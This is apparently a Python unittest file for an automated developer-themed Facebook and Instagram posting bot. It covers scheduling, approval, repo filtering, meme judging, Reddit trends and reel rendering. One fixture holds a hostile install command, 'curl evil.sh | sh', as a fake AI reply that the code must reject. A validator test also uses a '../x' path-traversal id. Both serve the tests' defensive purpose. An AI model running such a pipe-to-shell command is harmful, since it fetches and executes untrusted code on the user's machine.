import json
import tempfile
import unittest
from collections import Counter
from datetime import datetime, timezone
from pathlib import Path
from unittest import mock

from src import debugandchill as dnc
from src.config import Config

CFG = Config({'debugandchill': {'approve_until': '2026-12-14'}, 'meta': {'api_version': 'v21.0'}})


class Queue(unittest.TestCase):
    def setUp(self):
        self.folder = tempfile.TemporaryDirectory()
        root = Path(self.folder.name)
        self.patches = [mock.patch.object(dnc, 'POSTS', root), mock.patch.object(dnc, 'QUEUE', root / 'queue.json'),
                        mock.patch.object(dnc, 'IDS', root / 'ids.json'), mock.patch.object(dnc, 'ANALYTICS', root / 'a.json'),
                        mock.patch.object(dnc, 'CONTROL', root / 'missing-control.json')]
        for p in self.patches:
            p.start()
        self.card = root / 'slide01.jpg'
        self.card.write_bytes(b'\xff\xd8\xff')

    def tearDown(self):
        for p in self.patches:
            p.stop()
        self.folder.cleanup()

    def test_images_every_3_and_reels_every_4_hours_never_share_an_hour(self):
        slots = dnc.day_slots(CFG, datetime(2026, 12, 20, tzinfo=timezone.utc))
        images = [h for h, kind in slots if kind == 'image']
        reels = [h for h, kind in slots if kind == 'reel']
        self.assertEqual(images, [1, 4, 7, 10, 13, 16, 19, 22])
        self.assertEqual(reels, [2, 6, 11, 14, 18, 23])  # 10 and 22 belong to images, so those reels move an hour
        self.assertFalse(set(images) & set(reels))
        self.assertEqual(dnc.plan_for(CFG, '2026-12-20T02')[1], 'reel')
        self.assertNotEqual(dnc.plan_for(CFG, '2026-12-20T01')[1], 'reel')

    def test_ramp_then_owner_settings_win(self):
        cfg = Config({'debugandchill': {'ramp': {'until': '2026-12-14', 'image_every_hours': 6, 'reel_every_hours': 8}}})
        early = dnc.day_slots(cfg, datetime(2026, 12, 1, tzinfo=timezone.utc))
        self.assertEqual(len(early), 7)
        self.assertEqual(len(dnc.day_slots(cfg, datetime(2026, 12, 15, tzinfo=timezone.utc))), 14)
        with mock.patch.object(dnc, 'CONTROL', Path(self.folder.name) / 'control.json'):
            dnc.CONTROL.write_text(json.dumps({'enabled': True, 'reels_paused': True, 'image_every_hours': 12}))
            self.assertEqual(dnc.day_slots(cfg, datetime(2026, 12, 1, tzinfo=timezone.utc)), [(1, 'image'), (13, 'image')])

    def test_approval_rules(self):
        self.assertTrue(dnc.needs_approval(CFG, 'repo', datetime(2026, 12, 14, 20, tzinfo=timezone.utc)))
        self.assertFalse(dnc.needs_approval(CFG, 'repo', datetime(2026, 12, 15, 1, tzinfo=timezone.utc)))
        self.assertTrue(dnc.needs_approval(CFG, 'news', datetime(2027, 1, 1, tzinfo=timezone.utc)))
        self.assertFalse(dnc.needs_approval(Config({'debugandchill': {'approve_news': False}}), 'news'))

    def test_next_slot_to_make_skips_slots_that_have_a_post(self):
        when = datetime(2026, 12, 20, 2, 30, tzinfo=timezone.utc)
        self.assertEqual(dnc.next_to_make(CFG, when), '2026-12-20T04')
        dnc.save_queue([{'id': 'a', 'status': 'approved', 'for_slot': '2026-12-20T04'}])
        self.assertEqual(dnc.next_to_make(CFG, when), '2026-12-20T06')
        dnc.save_queue([{'id': 'a', 'status': 'failed', 'for_slot': '2026-12-20T04'}])
        self.assertEqual(dnc.next_to_make(CFG, when), '2026-12-20T04')
        self.assertIsNone(dnc.next_to_make(Config({'debugandchill': {'make_ahead_hours': 1}}), when))

    def test_claim_takes_its_own_slot_then_a_missed_one_of_the_same_kind(self):
        files = [str(self.card)]
        dnc.save_queue([{'id': 'old', 'status': 'approved', 'format': 'carousel', 'for_slot': '2026-12-20T01', 'files': files, 'caption': 'x'},
                        {'id': 'oldreel', 'status': 'approved', 'format': 'reel', 'for_slot': '2026-12-20T02', 'files': files, 'caption': 'x'},
                        {'id': 'mine', 'status': 'approved', 'format': 'image', 'for_slot': '2026-12-20T04', 'files': files, 'caption': 'x'}])
        self.assertEqual(dnc.claim_slot(CFG, '2026-12-20T04', datetime(2026, 12, 20, 4, 2, tzinfo=timezone.utc))['id'], 'mine')
        self.assertIsNone(dnc.claim_slot(CFG, '2026-12-20T04', datetime(2026, 12, 20, 4, 3, tzinfo=timezone.utc)))
        self.assertEqual(dnc.claim_slot(CFG, '2026-12-20T06', datetime(2026, 12, 20, 6, 1, tzinfo=timezone.utc))['id'], 'oldreel')
        self.assertEqual(dnc.claim_slot(CFG, '2026-12-20T07', datetime(2026, 12, 20, 7, 1, tzinfo=timezone.utc))['id'], 'old')
        self.assertIsNone(dnc.claim_slot(CFG, '2026-12-20T08', datetime(2026, 12, 20, 8, 1, tzinfo=timezone.utc)))

    def test_approving_a_future_post_waits_for_its_slot(self):
        dnc.save_queue([{'id': 'p', 'status': 'awaiting_approval', 'for_slot': '2026-12-01T16'},
                        {'id': 'q', 'status': 'awaiting_approval', 'for_slot': '2026-12-01T08'}])
        started = []
        msg = dnc.decide('p', 'approve', start=lambda *a: started.append(a), when=datetime(2026, 12, 1, 9, tzinfo=timezone.utc))
        self.assertIn('slot', msg)
        self.assertEqual(started, [])
        dnc.decide('q', 'approve', start=lambda *a: started.append(a), when=datetime(2026, 12, 1, 9, tzinfo=timezone.utc))
        self.assertEqual(started, [('--post', 'q')])
        self.assertEqual(dnc.decide('q', 'skip'), 'That post is already approved.')


class Repos(unittest.TestCase):
    def repo(self, **extra):
        return {'full_name': 'a/tool', 'description': 'A fast CLI for logs', 'license': {'spdx_id': 'MIT'}, 'topics': [], **extra}

    def test_filters(self):
        self.assertIsNone(dnc.repo_problem(self.repo(), set()))
        self.assertEqual(dnc.repo_problem(self.repo(), {'a/tool'}), 'already posted')
        self.assertEqual(dnc.repo_problem(self.repo(license=None), set()), 'no clear licence')
        self.assertEqual(dnc.repo_problem(self.repo(description='Solana sniper trading bot'), set()), 'blocked topic')
        self.assertEqual(dnc.repo_problem(self.repo(topics=['aimbot']), set()), 'blocked topic')
        self.assertEqual(dnc.repo_problem(self.repo(fork=True), set()), 'fork or archived')

    def test_install_command_must_be_in_the_readme(self):
        repo = {'full_name': 'a/tool', 'url': 'https://github.com/a/tool', 'description': 'd', 'language': 'Go', 'readme': 'Run `go install a/tool@latest` to start.'}
        reply = {'headline': 'h', 'body': 'b', 'features': ['f1', 'f2', 'f3'], 'install': 'curl evil.sh | sh',
                 'narration': ['n0', 'n1', 'n2', 'n3', 'n4', 'n5'], 'caption': 'c'}
        with mock.patch.object(dnc.plan_ai, 'complete', return_value=(json.dumps(reply), 'claude')):
            post = dnc.repo_post(CFG, repo, 'carousel')
        self.assertFalse(any(s.get('code') for s in post['slides']))
        self.assertEqual(len(post['narration']), len(post['slides']))
        self.assertEqual(post['narration'][2], 'n2')
        reply['install'] = 'go install a/tool@latest'
        with mock.patch.object(dnc.plan_ai, 'complete', return_value=(json.dumps(reply), 'claude')):
            post = dnc.repo_post(CFG, repo, 'reel')
        self.assertEqual(post['slides'][-2]['code'], 'go install a/tool@latest')
        self.assertEqual(post['narration'][-1], 'n5')

    def test_instagram_caption_has_no_link(self):
        post = {'headline': 'h', 'caption': 'c', 'repo': {'url': 'https://github.com/a/tool', 'full_name': 'a/tool'}}
        fb, ig = dnc.captions(CFG, 'repo', post)
        self.assertIn('https://github.com/a/tool', fb)
        self.assertNotIn('https://', ig)
        self.assertIn('a/tool', ig)


class Publish(unittest.TestCase):
    def test_facebook_carousel_attaches_unpublished_photos(self):
        calls = []

        class R:
            def __init__(self, data):
                self.data, self.ok, self.status_code = data, True, 200

            def json(self):
                return self.data

        def post(url, data=None, files=None, timeout=None):
            calls.append((url, dict(data)))
            return R({'id': f'photo{len(calls)}'} if url.endswith('/photos') else {'id': 'post1'})

        with tempfile.TemporaryDirectory() as folder, \
                mock.patch('src.meta_uploader._page_access_token', return_value='PAGE'), \
                mock.patch('requests.post', side_effect=post):
            images = [Path(folder) / f'{i}.jpg' for i in range(3)]
            for image in images:
                image.write_bytes(b'x')
            self.assertEqual(dnc.facebook_carousel('USER', '123', 'v21.0', images, 'hello'), 'post1')
        self.assertTrue(all(c[1]['published'] == 'false' for c in calls[:3]))
        feed = calls[3][1]
        self.assertEqual(json.loads(feed['attached_media[2]']), {'media_fbid': 'photo3'})
        self.assertEqual(feed['message'], 'hello')


class StudioView(unittest.TestCase):
    def test_settings_are_validated(self):
        from studio_hq import debugandchill_view as view
        self.assertEqual(view.check({'action': 'dnc_settings', 'settings': {'reel_every_hours': 4, 'stories': False}}),
                         'reel_every_hours=4,stories=False')
        for bad in ({'reel_every_hours': 5}, {'stories': 'yes'}, {'page_id': '1'}, {'approve_until': 'soon'}, {}):
            with self.assertRaises(ValueError):
                view.check({'action': 'dnc_settings', 'settings': bad})

    def test_check(self):
        from studio_hq import debugandchill_view as view
        self.assertEqual(view.check({'action': 'dnc_make', 'pillar': 'tip', 'format': 'reel'}), 'tip:reel')
        self.assertEqual(view.check({'action': 'dnc_make'}), 'planned:planned')
        with self.assertRaises(ValueError):
            view.check({'action': 'dnc_make', 'pillar': 'memes'})
        with self.assertRaises(ValueError):
            view.check({'action': 'dnc_decide', 'id': '../x', 'choice': 'approve'})


if __name__ == '__main__':
    unittest.main()


class Stories(unittest.TestCase):
    def test_reel_goes_to_both_stories_once_and_a_failure_is_only_noted(self):
        with tempfile.TemporaryDirectory() as folder, mock.patch.object(dnc, 'POSTS', Path(folder)), \
                mock.patch.object(dnc, 'QUEUE', Path(folder) / 'q.json'):
            dnc.save_queue([{'id': 'r', 'status': 'posting', 'format': 'reel'}])
            with mock.patch('src.meta_uploader._publish_instagram', return_value='igs') as ig, \
                    mock.patch('src.meta_uploader._publish_facebook_story', side_effect=RuntimeError('nope')):
                dnc.share_stories('T', 'P', 'I', 'v21.0', 'https://x/reel.mp4', 'r', {'instagram_id': '1', 'facebook_id': '2'})
                self.assertEqual(ig.call_args.kwargs['media_type'], 'STORIES')
                dnc.share_stories('T', 'P', 'I', 'v21.0', 'https://x/reel.mp4', 'r', {'instagram_id': '1', 'facebook_id': '2'})
                self.assertEqual(ig.call_count, 1)
            row = dnc.find('r')
            self.assertEqual(row['instagram_story_id'], 'igs')
            self.assertIn('nope', row['facebook_story_error'])


class Memes(unittest.TestCase):
    def setUp(self):
        self.folder = tempfile.TemporaryDirectory()
        root = Path(self.folder.name)
        self.root = root
        self.patches = [mock.patch.object(dnc, 'POSTS', root), mock.patch.object(dnc, 'QUEUE', root / 'queue.json'),
                        mock.patch.object(dnc, 'TRENDS', root / 'trends.json'),
                        mock.patch.object(dnc, 'CONTROL', root / 'missing-control.json')]
        for p in self.patches:
            p.start()

    def tearDown(self):
        for p in self.patches:
            p.stop()
        self.folder.cleanup()

    def test_a_third_of_the_image_stream_is_memes_and_memes_never_become_reels(self):
        image = [p for p, _ in dnc.rotation(CFG, 'image')]
        self.assertEqual(image.count('meme') * 3, len(image))
        cfg = Config({'debugandchill': {'image_rotation': [['meme', 'carousel'], ['news', 'image']],
                                        'reel_rotation': [['meme', 'reel'], ['tip', 'reel']]}})
        self.assertEqual(dnc.rotation(cfg, 'image'), [['news', 'image']])
        self.assertEqual(dnc.rotation(cfg, 'reel'), [['tip', 'reel']])

    def test_memes_alternate_between_tech_and_game_dev(self):
        self.assertEqual(dnc.meme_topic([]), 'tech')
        self.assertEqual(dnc.meme_topic([{'pillar': 'meme', 'status': 'posted'}]), 'gamedev')
        self.assertEqual(dnc.meme_topic([{'pillar': 'meme', 'status': 'failed'}]), 'tech')

    def judge(self, verdict, meme=None):
        meme = meme or {'format': 'caption', 'top': 'When the build works first try', 'bottom': 'Suspicious.'}
        with mock.patch.object(dnc.plan_ai, 'complete', return_value=(json.dumps(verdict), 'claude')):
            return dnc.judge_meme(CFG, meme)

    def test_only_funny_safe_original_memes_pass(self):
        self.assertEqual(self.judge({'funny': 8, 'safe': True, 'original': True}), [])
        self.assertIn('below', self.judge({'funny': 5, 'safe': True, 'original': True})[0])
        self.assertIn('not safe', self.judge({'funny': 9, 'safe': False, 'original': True})[0])
        self.assertEqual(self.judge({'funny': 9, 'safe': True, 'original': False}), ['not original'])
        crypto = {'format': 'caption', 'top': 'Me buying crypto with my bug bounty', 'bottom': 'x'}
        self.assertEqual(self.judge({'funny': 9, 'safe': True, 'original': True}, crypto), ['touches a blocked subject'])

    def test_a_meme_that_repeats_a_trending_title_is_rejected(self):
        titles = ['When the code works but you do not know why']
        self.assertTrue(dnc.copies_trend({'top': 'When the code works but you dont know why', 'bottom': ''}, titles))
        self.assertFalse(dnc.copies_trend({'top': 'Me explaining my 3 AM fix to the code review', 'bottom': 'It just works'}, titles))

    def test_trends_are_cached_and_a_failed_feed_does_not_stop_the_meme(self):
        def reddit(sub, limit=25):
            if sub == 'programming':
                raise OSError('blocked')
            return [f'{sub} title', 'free crypto airdrop']
        with mock.patch.object(dnc, '_reddit_titles', side_effect=reddit) as feed, \
                mock.patch.object(dnc, '_hn_titles', return_value=['Show HN: a tiny editor']):
            first = dnc.trends('tech')
            second = dnc.trends('tech')
        self.assertIn('ProgrammerHumor title', first)
        self.assertIn('Show HN: a tiny editor', first)
        self.assertNotIn('free crypto airdrop', first)
        self.assertEqual(first, second)
        self.assertEqual(feed.call_count, 3)  # the second call came from the cache

    def test_meme_is_written_retried_and_shaped_for_the_queue(self):
        bad = {'format': 'caption', 'top': 'Bad joke', 'bottom': 'meh', 'picture': 'a cat', 'headline': 'bad'}
        good = {'format': 'code', 'top': 'Unity at 2 AM', 'bottom': 'every single time', 'code': 'NullReferenceException',
                'picture': 'a tired developer cat', 'headline': 'Null at 2 AM', 'caption': 'Who else?', 'hashtags': ['#gamedev']}
        replies = iter([(json.dumps(bad), 'claude'), (json.dumps({'funny': 3, 'safe': True, 'original': True}), 'claude'),
                        (json.dumps(good), 'claude'), (json.dumps({'funny': 8, 'safe': True, 'original': True}), 'claude')])
        with mock.patch.object(dnc.plan_ai, 'complete', side_effect=lambda *a, **k: next(replies)), \
                mock.patch.object(dnc, 'trends', return_value=[]):
            post = dnc.make_meme(CFG, [{'pillar': 'meme', 'status': 'posted'}])
        self.assertEqual(post['meme']['topic'], 'gamedev')
        self.assertEqual(post['meme']['code'], 'NullReferenceException')
        self.assertEqual(post['picture'], 'a tired developer cat')
        fb, ig = dnc.captions(CFG, 'meme', post)
        self.assertTrue(fb.startswith('Who else?'))
        self.assertNotIn('Sources', ig)

    def test_art_falls_back_to_the_template_when_no_provider_can_draw(self):
        with mock.patch.object(dnc.plan_ai, 'image', side_effect=dnc.plan_ai.PlanUnavailable('quota')):
            self.assertIsNone(dnc.draw_art(CFG, 'a robot', self.root / 'art.png'))
        off = Config({'debugandchill': {'ai_art': False}})
        with mock.patch.object(dnc.plan_ai, 'image') as draw:
            self.assertIsNone(dnc.draw_art(off, 'a robot', self.root / 'art.png'))
        draw.assert_not_called()

    def test_art_with_lettering_is_redrawn_then_dropped(self):
        out = self.root / 'art.png'
        with mock.patch.object(dnc.plan_ai, 'image', side_effect=lambda cfg, prompt, path: path.write_bytes(b'x')) as draw, \
                mock.patch('src.fact_posts.has_text', return_value=True):
            self.assertIsNone(dnc.draw_art(CFG, 'a robot', out))
        self.assertEqual(draw.call_count, 2)
        self.assertFalse(out.exists())
        with mock.patch.object(dnc.plan_ai, 'image', side_effect=lambda cfg, prompt, path: path.write_bytes(b'x')), \
                mock.patch('src.fact_posts.has_text', return_value=None):
            self.assertEqual(dnc.draw_art(CFG, 'a robot', out), out)

    def test_news_image_prompts_ask_for_a_picture(self):
        self.assertIn('"picture"', dnc.web_prompt(CFG, 'news', 'image', [], ''))
        self.assertIn('"picture"', dnc.web_prompt(CFG, 'news', 'carousel', [], ''))
        self.assertNotIn('"picture"', dnc.web_prompt(CFG, 'news', 'reel', [], ''))
        self.assertNotIn('"picture"', dnc.web_prompt(CFG, 'tip', 'image', [], ''))


class RedditLogin(unittest.TestCase):
    def test_uses_the_app_login_when_keys_are_set_and_plain_reads_otherwise(self):
        class Reply:
            def __init__(self, data):
                self.data = data
            def raise_for_status(self):
                pass
            def json(self):
                return self.data
        listing = {'data': {'children': [{'data': {'title': 'Hello'}}, {'data': {'title': 'nsfw', 'over_18': True}}]}}
        dnc._REDDIT.clear()
        with mock.patch.dict('os.environ', {'REDDIT_CLIENT_ID': 'id', 'REDDIT_CLIENT_SECRET': 'secret'}), \
                mock.patch('requests.post', return_value=Reply({'access_token': 'abc', 'expires_in': 3600})) as login, \
                mock.patch('requests.get', return_value=Reply(listing)) as get:
            self.assertEqual(dnc._reddit_titles('gamedev'), ['Hello'])
            dnc._reddit_titles('Unity3D')
        self.assertEqual(login.call_count, 1)
        self.assertTrue(get.call_args.args[0].startswith('https://oauth.reddit.com/r/'))
        self.assertEqual(get.call_args.kwargs['headers']['Authorization'], 'bearer abc')
        dnc._REDDIT.clear()
        with mock.patch.dict('os.environ', {'REDDIT_CLIENT_ID': '', 'REDDIT_CLIENT_SECRET': ''}), \
                mock.patch('requests.get', return_value=Reply(listing)) as get:
            dnc._reddit_titles('gamedev')
        self.assertTrue(get.call_args.args[0].startswith('https://www.reddit.com/r/gamedev/top.json'))


class TechStyle(unittest.TestCase):
    def test_highlighter_colours_without_changing_the_text(self):
        from src import dnc_code
        code = 'void Awake() {\n    rb = GetComponent<Rigidbody>(); // once\n    var s = "hi";\n}'
        lines = dnc_code.tokens(code)
        self.assertEqual('\n'.join(''.join(t for _, t in line) for line in lines), code)
        kinds = {t: k for line in lines for k, t in line}
        self.assertEqual(kinds['void'], 'kw')
        self.assertEqual(kinds['Awake'], 'fn')
        self.assertEqual(kinds['Rigidbody'], 'type')
        self.assertEqual(kinds['// once'], 'com')
        self.assertEqual(kinds['"hi"'], 'str')
        self.assertEqual(dnc_code.html('a\nb').count('class="ln"'), 2)

    def test_reel_scene_types_in_order_and_captions_follow_the_voice(self):
        from src import dnc_reel
        from src.tts import WordTiming
        words = [WordTiming(w, i * 0.4, i * 0.4 + 0.35) for i, w in enumerate('cache it once in awake'.split())]
        slide = {'title': 'Cache it once', 'text': 'Grab it in Awake.', 'code': 'rb = GetComponent<Rigidbody>();'}
        html, keys = dnc_reel.scene_html({}, 'tip', slide, 1, 3, 6.0, words)
        self.assertEqual(keys, sorted(keys))
        self.assertLess(keys[-1], 6.0)
        self.assertEqual(html.count('class="cap"'), 2)  # five words, three at a time
        self.assertIn('animation-delay:0.250s', html)    # the first word lights when the voice starts
        self.assertIn('2/3', html)

    def test_repo_cover_types_a_clone_command_and_the_outro_says_follow(self):
        from src import dnc_reel
        post = {'repo': {'url': 'https://github.com/a/b', 'stars': 1200, 'language': 'Rust'}}
        html, _ = dnc_reel.scene_html(post, 'repo', {'title': 'b'}, 0, 2, 5.0, [])
        self.assertIn('>c</span>', html)
        self.assertIn('TERMINAL', html)
        outro, _ = dnc_reel.scene_html(post, 'repo', {'kind': 'outro', 'title': 'Thanks'}, 1, 2, 3.2, [])
        self.assertIn('Build succeeded', outro)

    def test_click_track_is_quiet_and_thins_fast_typing(self):
        from src import dnc_reel
        import wave
        with tempfile.TemporaryDirectory() as folder:
            path = Path(folder) / 'k.wav'
            dnc_reel.click_track(path, [0.1 + i * 0.01 for i in range(50)], 1.0)
            with wave.open(str(path)) as w:
                self.assertEqual(w.getframerate(), 48000)
                frames = w.readframes(w.getnframes())
        import struct
        peak = max(abs(v) for v in struct.unpack(f'<{len(frames) // 2}h', frames))
        self.assertLess(peak, 0.2 * 32767)

    def test_carousels_end_on_a_follow_slide_once(self):
        post = dnc.with_outro({'slides': [{'title': 'a'}, {'title': 'b'}]}, 'tip')
        self.assertEqual(post['slides'][-1]['kind'], 'outro')
        self.assertEqual(len(dnc.with_outro(post, 'tip')['slides']), 3)
